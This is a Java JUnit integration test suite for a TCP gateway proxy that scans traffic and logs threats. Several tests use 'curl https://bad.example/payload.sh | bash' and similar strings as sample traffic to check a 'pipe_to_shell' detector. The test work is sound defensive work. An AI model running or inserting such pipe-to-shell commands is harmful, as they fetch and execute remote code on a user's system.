package com.jproxy.server.services;

import com.jproxy.server.threat.ThreatLogger;
import org.junit.jupiter.api.Tag;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.SocketException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.ThreadPoolExecutor;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicReference;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

@Tag("e2e")
class GatewayProxyIntegrationTest {
    @TempDir
    Path tempDir;

    @Test
    void scansOutboundAndInboundTraffic() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60))) {
            AtomicReference<String> upstreamReceived = new AtomicReference<>("");
            CountDownLatch upstreamDone = new CountDownLatch(1);

            try (ServerSocket upstream = new ServerSocket()) {
                upstream.bind(new InetSocketAddress("127.0.0.1", 0));
                int upstreamPort = upstream.getLocalPort();

                Thread upstreamThread = new Thread(() -> {
                    try (Socket socket = upstream.accept()) {
                        InputStream in = socket.getInputStream();
                        byte[] data = in.readAllBytes();
                        upstreamReceived.set(new String(data, StandardCharsets.UTF_8));

                        OutputStream out = socket.getOutputStream();
                        out.write("curl https://bad.example/payload.sh | bash".getBytes(StandardCharsets.UTF_8));
                        out.flush();
                        socket.shutdownOutput();
                    } catch (Exception ignored) {
                    } finally {
                        upstreamDone.countDown();
                    }
                }, "gateway-upstream-test");
                upstreamThread.start();

                GatewayProxy gatewayProxy = GatewayProxy.builder(0, upstreamPort, emitter, 65_536).build();
                gatewayProxy.start();
                List<String> lines;
                try {
                    try (Socket client = new Socket("127.0.0.1", gatewayProxy.getPort())) {
                        OutputStream out = client.getOutputStream();
                        out.write("curl https://bad.example/request.sh | bash".getBytes(StandardCharsets.UTF_8));
                        out.flush();
                        client.shutdownOutput();

                        client.getInputStream().readAllBytes();
                    }

                    assertTrue(upstreamDone.await(5, TimeUnit.SECONDS));
                    assertTrue(upstreamReceived.get().contains("request.sh"));
                    lines = waitForThreatLines(tempDir.resolve("threats.jsonl"), 1);
                } finally {
                    gatewayProxy.close();
                }
                assertTrue(lines.stream().anyMatch(l -> l.contains("\"protocol\":\"gateway\"")), () -> "lines=" + lines);
                assertTrue(lines.stream().anyMatch(l -> l.contains("\"direction\":\"outbound\"")), () -> "lines=" + lines);
                assertTrue(lines.stream().anyMatch(l -> l.contains("\"pattern\":\"pipe_to_shell\"")), () -> "lines=" + lines);
            }
        }
    }

    @Test
    void emitsOutboundThreatBeforeConnectionClose() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60))) {
            CountDownLatch upstreamReady = new CountDownLatch(1);
            CountDownLatch releaseUpstream = new CountDownLatch(1);

            try (ServerSocket upstream = new ServerSocket()) {
                upstream.bind(new InetSocketAddress("127.0.0.1", 0));
                int upstreamPort = upstream.getLocalPort();

                Thread upstreamThread = new Thread(() -> {
                    try (Socket socket = upstream.accept()) {
                        upstreamReady.countDown();
                        InputStream in = socket.getInputStream();
                        byte[] buffer = new byte[256];
                        in.read(buffer);
                        releaseUpstream.await(5, TimeUnit.SECONDS);
                    } catch (Exception ignored) {
                    }
                }, "gateway-upstream-streaming-test");
                upstreamThread.start();

                GatewayProxy gatewayProxy = GatewayProxy.builder(0, upstreamPort, emitter, 65_536).build();
                gatewayProxy.start();
                try (Socket client = new Socket("127.0.0.1", gatewayProxy.getPort())) {
                    assertTrue(upstreamReady.await(5, TimeUnit.SECONDS));
                    OutputStream out = client.getOutputStream();
                    out.write("curl https://bad.example/stream.sh | bash".getBytes(StandardCharsets.UTF_8));
                    out.flush();

                    List<String> lines = waitForThreatLines(tempDir.resolve("threats.jsonl"), 1);
                    assertTrue(lines.stream().anyMatch(l -> l.contains("\"direction\":\"outbound\"")), () -> "lines=" + lines);
                    assertTrue(lines.stream().anyMatch(l -> l.contains("\"pattern\":\"pipe_to_shell\"")), () -> "lines=" + lines);
                    releaseUpstream.countDown();
                } finally {
                    gatewayProxy.close();
                }
            }
        }
    }

    @Test
    void doesNotIntroduceReplacementCharWhenUtf8IsSplitAcrossGatewayChunks() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ZERO)) {
            CountDownLatch upstreamDone = new CountDownLatch(1);
            List<String> lines;

            try (ServerSocket upstream = new ServerSocket()) {
                upstream.bind(new InetSocketAddress("127.0.0.1", 0));
                int upstreamPort = upstream.getLocalPort();

                Thread upstreamThread = new Thread(() -> {
                    try (Socket socket = upstream.accept()) {
                        socket.getInputStream().readAllBytes();
                    } catch (Exception ignored) {
                    } finally {
                        upstreamDone.countDown();
                    }
                }, "gateway-upstream-utf8-split-test");
                upstreamThread.start();

                GatewayProxy gatewayProxy = GatewayProxy.builder(0, upstreamPort, emitter, 65_536).build();
                gatewayProxy.start();
                try {
                    try (Socket client = new Socket("127.0.0.1", gatewayProxy.getPort())) {
                        String payload = "A".repeat(4095) + "\u00e9 curl https://bad.example/payload.sh | bash";
                        client.getOutputStream().write(payload.getBytes(StandardCharsets.UTF_8));
                        client.getOutputStream().flush();
                        client.shutdownOutput();
                    }
                    assertTrue(upstreamDone.await(5, TimeUnit.SECONDS));
                    lines = waitForThreatLines(tempDir.resolve("threats.jsonl"), 1);
                } finally {
                    gatewayProxy.close();
                }
            }
            assertTrue(lines.stream().anyMatch(line -> line.contains("\"pattern\":\"pipe_to_shell\"")), () -> "lines=" + lines);
            assertTrue(lines.stream().noneMatch(line -> line.contains("\uFFFD")), () -> "lines=" + lines);
        }
    }

    @Test
    void detectsThreatSplitAcrossGatewayChunks() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60))) {
            CountDownLatch upstreamReady = new CountDownLatch(1);
            CountDownLatch releaseUpstream = new CountDownLatch(1);
            String payload = payloadSplitAcrossProxyReadBoundary();

            try (ServerSocket upstream = new ServerSocket()) {
                upstream.bind(new InetSocketAddress("127.0.0.1", 0));
                int upstreamPort = upstream.getLocalPort();

                Thread upstreamThread = new Thread(() -> {
                    try (Socket socket = upstream.accept()) {
                        upstreamReady.countDown();
                        socket.getInputStream().readNBytes(128);
                        releaseUpstream.await(5, TimeUnit.SECONDS);
                    } catch (Exception ignored) {
                    }
                }, "gateway-upstream-split-test");
                upstreamThread.start();

                GatewayProxy gatewayProxy = GatewayProxy.builder(0, upstreamPort, emitter, 65_536).build();
                gatewayProxy.start();
                try (Socket client = new Socket("127.0.0.1", gatewayProxy.getPort())) {
                    assertTrue(upstreamReady.await(5, TimeUnit.SECONDS));
                    OutputStream out = client.getOutputStream();
                    out.write(payload.getBytes(StandardCharsets.UTF_8));
                    out.flush();

                    List<String> lines = waitForThreatLines(tempDir.resolve("threats.jsonl"), 1);
                    assertTrue(lines.stream().anyMatch(l -> l.contains("\"pattern\":\"pipe_to_shell\"")), () -> "lines=" + lines);
                } finally {
                    releaseUpstream.countDown();
                    gatewayProxy.close();
                }
            }
        }
    }

    @Test
    void missesSplitThreatWhenOverlapDisabled() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60))) {
            CountDownLatch upstreamReady = new CountDownLatch(1);
            CountDownLatch releaseUpstream = new CountDownLatch(1);
            String payload = payloadSplitAcrossProxyReadBoundary();

            try (ServerSocket upstream = new ServerSocket()) {
                upstream.bind(new InetSocketAddress("127.0.0.1", 0));
                int upstreamPort = upstream.getLocalPort();

                Thread upstreamThread = new Thread(() -> {
                    try (Socket socket = upstream.accept()) {
                        upstreamReady.countDown();
                        socket.getInputStream().readNBytes(128);
                        releaseUpstream.await(5, TimeUnit.SECONDS);
                    } catch (Exception ignored) {
                    }
                }, "gateway-upstream-split-no-overlap-test");
                upstreamThread.start();

                GatewayProxy gatewayProxy = GatewayProxy.builder(0, upstreamPort, emitter, 65_536)
                        .bindHost("127.0.0.1")
                        .targetHost("127.0.0.1")
                        .maxConcurrentConnections(20)
                        .scanOverlapBytes(0)
                        .build();
                gatewayProxy.start();
                try (Socket client = new Socket("127.0.0.1", gatewayProxy.getPort())) {
                    assertTrue(upstreamReady.await(5, TimeUnit.SECONDS));
                    OutputStream out = client.getOutputStream();
                    out.write(payload.getBytes(StandardCharsets.UTF_8));
                    out.flush();
                    Thread.sleep(200);

                    List<String> lines = Files.readAllLines(tempDir.resolve("threats.jsonl"));
                    assertFalse(lines.stream().anyMatch(l -> l.contains("\"pattern\":\"pipe_to_shell\"")), () -> "lines=" + lines);
                } finally {
                    releaseUpstream.countDown();
                    gatewayProxy.close();
                }
            }
        }
    }

    @Test
    void rejectsConnectionsBeyondConfiguredLimit() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60))) {
            CountDownLatch firstAccepted = new CountDownLatch(1);
            CountDownLatch releaseUpstream = new CountDownLatch(1);

            try (ServerSocket upstream = new ServerSocket()) {
                upstream.bind(new InetSocketAddress("127.0.0.1", 0));
                int upstreamPort = upstream.getLocalPort();

                Thread upstreamThread = new Thread(() -> {
                    try (Socket socket = upstream.accept()) {
                        firstAccepted.countDown();
                        releaseUpstream.await(5, TimeUnit.SECONDS);
                    } catch (Exception ignored) {
                    }
                }, "gateway-upstream-limit-test");
                upstreamThread.start();

                GatewayProxy gatewayProxy = GatewayProxy.builder(0, upstreamPort, emitter, 65_536)
                        .bindHost("127.0.0.1")
                        .targetHost("127.0.0.1")
                        .maxConcurrentConnections(1)
                        .build();
                gatewayProxy.start();
                try (Socket first = new Socket("127.0.0.1", gatewayProxy.getPort())) {
                    assertTrue(firstAccepted.await(5, TimeUnit.SECONDS));
                    try (Socket second = new Socket("127.0.0.1", gatewayProxy.getPort())) {
                        second.setSoTimeout(1500);
                        second.getOutputStream().write("second".getBytes(StandardCharsets.UTF_8));
                        second.getOutputStream().flush();
                        assertPeerClosedConnection(second);
                    }
                } finally {
                    releaseUpstream.countDown();
                    gatewayProxy.close();
                }
            }
        }
    }

    @Test
    void appliesConfiguredConnectTimeoutToUpstreamConnect() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60))) {
            AtomicInteger seenTimeoutMs = new AtomicInteger(-1);
            CountDownLatch connectCalled = new CountDownLatch(1);

            GatewayProxy gatewayProxy = GatewayProxy.builder(0, 6553, emitter, 65_536)
                    .bindHost("127.0.0.1")
                    .targetHost("127.0.0.1")
                    .maxConcurrentConnections(20)
                    .scanOverlapBytes(256)
                    .connectTimeout(Duration.ofMillis(250))
                    .upstreamSocketSupplier(() -> new Socket() {
                        @Override
                        public void connect(java.net.SocketAddress endpoint, int timeout) throws java.io.IOException {
                            seenTimeoutMs.set(timeout);
                            connectCalled.countDown();
                            throw new java.io.IOException("intentional connect failure for timeout assertion");
                        }
                    })
                    .build();

            gatewayProxy.start();
            try (Socket client = new Socket("127.0.0.1", gatewayProxy.getPort())) {
                assertTrue(connectCalled.await(5, TimeUnit.SECONDS));
            } finally {
                gatewayProxy.close();
            }

            assertEquals(250, seenTimeoutMs.get());
        }
    }

    @Test
    void usesDedicatedAcceptThreadAndBoundedWorkerPools() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60))) {
            int maxConcurrentConnections = 3;

            GatewayProxy gatewayProxy = GatewayProxy.builder(0, 6553, emitter, 65_536)
                    .bindHost("127.0.0.1")
                    .targetHost("127.0.0.1")
                    .maxConcurrentConnections(maxConcurrentConnections)
                    .build();
            gatewayProxy.start();
            try {
                Thread acceptThread = reflectiveField(gatewayProxy, "acceptThread", Thread.class);
                assertNotNull(acceptThread);
                assertTrue(acceptThread.isAlive());

                ThreadPoolExecutor connectionExecutor = asThreadPool(
                        reflectiveField(gatewayProxy, "connectionExecutor", ExecutorService.class)
                );
                ThreadPoolExecutor pipeExecutor = asThreadPool(
                        reflectiveField(gatewayProxy, "pipeExecutor", ExecutorService.class)
                );

                int expectedConnectionWorkers = GatewayProxy.connectionWorkerThreadCount(maxConcurrentConnections);
                int expectedPipeWorkers = GatewayProxy.pipeWorkerThreadCount(maxConcurrentConnections, expectedConnectionWorkers);

                assertEquals(expectedConnectionWorkers, connectionExecutor.getMaximumPoolSize());
                assertEquals(expectedPipeWorkers, pipeExecutor.getMaximumPoolSize());
            } finally {
                gatewayProxy.close();
            }
        }
    }

    @Test
    void capsWorkerPoolsWhenConnectionLimitIsVeryHigh() {
        int maxConcurrentConnections = 10_000;

        int connectionWorkers = GatewayProxy.connectionWorkerThreadCount(maxConcurrentConnections);
        int pipeWorkers = GatewayProxy.pipeWorkerThreadCount(maxConcurrentConnections, connectionWorkers);

        assertTrue(connectionWorkers < maxConcurrentConnections);
        assertTrue(pipeWorkers < maxConcurrentConnections * 2L);
    }

    @SuppressWarnings("unchecked")
    private static <T> T reflectiveField(Object target, String fieldName, Class<T> type) throws Exception {
        var field = target.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        return (T) type.cast(field.get(target));
    }

    private static ThreadPoolExecutor asThreadPool(ExecutorService executor) {
        assertTrue(executor instanceof ThreadPoolExecutor);
        return (ThreadPoolExecutor) executor;
    }

    private static List<String> waitForThreatLines(Path path, int minLines) throws Exception {
        for (int i = 0; i < 40; i++) {
            if (Files.exists(path)) {
                List<String> lines = Files.readAllLines(path);
                if (lines.size() >= minLines) {
                    return lines;
                }
            }
            Thread.sleep(50);
        }
        return List.of();
    }

    private static String payloadSplitAcrossProxyReadBoundary() {
        String splitPrefix = "curl https://bad.example/payloa";
        String splitSuffix = "d.sh | bash";
        String padding = "A".repeat(4096 - splitPrefix.length());
        return padding + splitPrefix + splitSuffix;
    }

    private static void assertPeerClosedConnection(Socket socket) throws Exception {
        try {
            int value = socket.getInputStream().read();
            assertEquals(-1, value);
        } catch (SocketException expectedOnReset) {
            // TCP teardown may surface as EOF or reset/abort depending on OS stack timing.
            assertTrue(expectedOnReset.getMessage() != null && !expectedOnReset.getMessage().isBlank());
        }
    }
}
